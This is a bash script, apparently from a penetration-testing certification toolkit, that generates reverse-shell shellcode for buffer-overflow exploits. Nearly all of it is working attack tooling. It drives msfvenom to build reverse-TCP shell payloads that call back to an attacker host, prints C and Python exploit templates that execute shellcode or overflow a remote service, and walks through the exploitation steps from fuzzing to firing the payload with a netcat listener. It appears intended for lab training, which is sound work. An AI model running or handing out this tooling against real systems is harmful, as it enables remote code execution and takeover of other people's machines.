#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Shellcode Generator for BOF Exploits
#
# Usage:
#   ./shellcode_gen.sh <LHOST> <LPORT> [ARCH] [FORMAT]
#
# ARCH:   x86 | x64 | linux_x86 | linux_x64 (default: x86)
# FORMAT: c | python | hex | raw | ps1 | all  (default: all)
#
# Example:
#   ./shellcode_gen.sh 192.168.45.178 4444 x86 all
#   ./shellcode_gen.sh 192.168.45.178 443 x64 c
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

LHOST="${1:-}"
LPORT="${2:-}"
ARCH="${3:-x86}"
FORMAT="${4:-all}"

if [[ -z "$LHOST" || -z "$LPORT" ]]; then
    echo "Usage: $0 <LHOST> <LPORT> [x86|x64|linux_x86|linux_x64] [c|python|hex|raw|ps1|all]"
    exit 1
fi

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

OUT_DIR="/tmp/shellcode_${LHOST//./}_${LPORT}_${ARCH}"
mkdir -p "$OUT_DIR"

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║         SHELLCODE GENERATOR FOR BOF EXPLOITS            ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "LHOST  : $LHOST"
echo "LPORT  : $LPORT"
echo "Arch   : $ARCH"
echo "Format : $FORMAT"
echo "OutDir : $OUT_DIR"
echo

# Map arch to msfvenom payload
case "${ARCH,,}" in
    x86)        MSF_PAYLOAD="windows/shell_reverse_tcp" ;;
    x64)        MSF_PAYLOAD="windows/x64/shell_reverse_tcp" ;;
    linux_x86)  MSF_PAYLOAD="linux/x86/shell_reverse_tcp" ;;
    linux_x64)  MSF_PAYLOAD="linux/x64/shell_reverse_tcp" ;;
    *)          MSF_PAYLOAD="windows/shell_reverse_tcp"; warn "Unknown arch, defaulting to x86" ;;
esac

info "Payload: $MSF_PAYLOAD → $LHOST:$LPORT"

HAS_MSF=$(command -v msfvenom >/dev/null 2>&1 && echo "yes" || echo "no")

gen_format() {
    local fmt="$1" ext="$2" desc="$3"
    label "$desc"

    if [[ "$HAS_MSF" == "yes" ]]; then
        local OUT_FILE="$OUT_DIR/shellcode.$ext"

        msfvenom -p "$MSF_PAYLOAD" \
            LHOST="$LHOST" LPORT="$LPORT" \
            -b '\x00\x0a\x0d' \
            -f "$fmt" \
            -o "$OUT_FILE" 2>/dev/null \
            && ok "Generated: $OUT_FILE" \
            || warn "msfvenom failed for format: $fmt"

        if [[ -f "$OUT_FILE" ]]; then
            echo
            echo "--- Content Preview ---"
            head -c 2000 "$OUT_FILE"
            echo
        fi
    else
        warn "msfvenom not found — showing template only."
    fi
}

# ─────────────────────────────────────────────
# Generate based on format choice
# ─────────────────────────────────────────────
case "${FORMAT,,}" in
    c|all)
        gen_format "c" "c" "C ARRAY FORMAT (for C/C++ exploit)"
        label "C EXPLOIT TEMPLATE"
        cat << 'EOF'
// BOF Exploit Template — C
#include <stdio.h>
#include <string.h>
#include <stdlib.h>

// Replace with output from shellcode_gen.sh
unsigned char shellcode[] = {
    // PASTE C ARRAY HERE
};

int main() {
    // Option A: Stack execution (simple)
    void (*fp)() = (void(*)())shellcode;
    fp();

    // Option B: VirtualAlloc (Windows, bypasses DEP/NX)
    // LPVOID mem = VirtualAlloc(0, sizeof(shellcode),
    //     MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    // RtlMoveMemory(mem, shellcode, sizeof(shellcode));
    // ((void(*)())mem)();
    return 0;
}

// Compile: x86_64-w64-mingw32-gcc exploit.c -o exploit.exe
// Compile x86: i686-w64-mingw32-gcc exploit.c -o exploit32.exe
EOF
        ;;&

    python|all)
        gen_format "python" "py" "PYTHON FORMAT (for Python exploit scripts)"
        label "PYTHON EXPLOIT TEMPLATE"
        cat << EOF
#!/usr/bin/env python3
# BOF Exploit Template — Python
import socket, struct

# Shellcode: msfvenom -p $MSF_PAYLOAD LHOST=$LHOST LPORT=$LPORT -b '\\x00\\x0a\\x0d' -f python
# PASTE SHELLCODE PYTHON ARRAY HERE:
buf  = b""
buf += b"\\xdb\\xc0..."  # REPLACE WITH GENERATED

# BOF offset (find with cyclic/pattern_create)
OFFSET = 0  # UPDATE THIS VALUE
# JMP ESP / Return address (from !mona jmp -r esp)
RET    = struct.pack("<I", 0x00000000)  # UPDATE THIS
# NOP sled before shellcode
NOPS   = b"\\x90" * 16

target = ("TARGET_IP", TARGET_PORT)
payload = b"A" * OFFSET + RET + NOPS + buf

s = socket.socket()
s.connect(target)
# Modify banner handling for specific service:
banner = s.recv(1024)
print("[*] Banner:", banner.decode(errors='ignore'))
s.send(payload + b"\\r\\n")
s.close()
print("[+] Payload sent. Check listener on $LHOST:$LPORT")
EOF
        ;;&

    hex|all)
        gen_format "hex" "hex" "HEX FORMAT"
        label "HEX TO BINARY CONVERSION"
        echo "  # Convert hex to raw binary:"
        echo "  xxd -r -p $OUT_DIR/shellcode.hex > $OUT_DIR/shellcode.bin"
        echo "  # Verify: file $OUT_DIR/shellcode.bin"
        ;;&

    raw|all)
        gen_format "raw" "bin" "RAW BINARY FORMAT"
        if [[ -f "$OUT_DIR/shellcode.bin" ]]; then
            echo "  Shellcode size: $(wc -c < "$OUT_DIR/shellcode.bin" 2>/dev/null) bytes"
            echo "  Hexdump:"
            xxd "$OUT_DIR/shellcode.bin" | head -n 10
        fi
        ;;&

    ps1|all)
        gen_format "ps1" "ps1" "POWERSHELL FORMAT"
        ;;&
esac

# ─────────────────────────────────────────────
# Bad Character Test Shellcode
# ─────────────────────────────────────────────
label "BAD CHARACTER TEST SHELLCODE"
echo "  # Generate badchar test shellcode (all bytes 0x01-0xFF):"
echo "  msfvenom -p generic/custom CUSTOM=\$(python3 -c \"print(''.join(chr(i) for i in range(1,256)))\") -f python"
echo
echo "  # Or use this Python snippet:"
cat << 'PYEOF'
# Generate badchar test string:
badchars = b""
for i in range(1, 256):
    badchars += bytes([i])
print("badchars =", badchars)
print(f"Length: {len(badchars)} bytes")
# Send this as part of your BOF payload after OFFSET
# Then inspect memory in Immunity Debugger to find skipped bytes
PYEOF

# ─────────────────────────────────────────────
# BOF Workflow Reference
# ─────────────────────────────────────────────
label "BOF EXPLOITATION WORKFLOW"
echo -e "${GREEN}Step 1: Fuzz to find crash${NC}"
echo "  python3 -c \"print('A' * 5000)\" | nc TARGET PORT"
echo
echo -e "${GREEN}Step 2: Find exact offset${NC}"
echo "  # Generate pattern:"
echo "  msf-pattern_create -l 5000 > pattern.txt"
echo "  # Send pattern, note EIP value in Immunity"
echo "  # Find offset:"
echo "  msf-pattern_offset -l 5000 -q <EIP_VALUE>"
echo
echo -e "${GREEN}Step 3: Find JMP ESP (return address)${NC}"
echo "  # In Immunity Debugger with mona:"
echo "  !mona modules                  # Find no-ASLR/SafeSEH module"
echo "  !mona jmp -r esp -m 'module'   # Find JMP ESP gadget"
echo "  # Note the address (little-endian in payload)"
echo
echo -e "${GREEN}Step 4: Find bad characters${NC}"
echo "  # Send badchars after offset, check Immunity for skipped bytes"
echo "  # Remove found bad chars from shellcode with: -b '\\x00\\x0a\\x0d\\x??'"
echo
echo -e "${GREEN}Step 5: Generate & fire shellcode${NC}"
echo "  msfvenom -p $MSF_PAYLOAD LHOST=$LHOST LPORT=$LPORT -b '\\x00\\x0a\\x0d' -f python"
echo "  # Add 16+ NOP sled before shellcode"
echo "  nc -lvnp $LPORT  # Start listener"
echo

ok "Shellcode files saved to: $OUT_DIR"
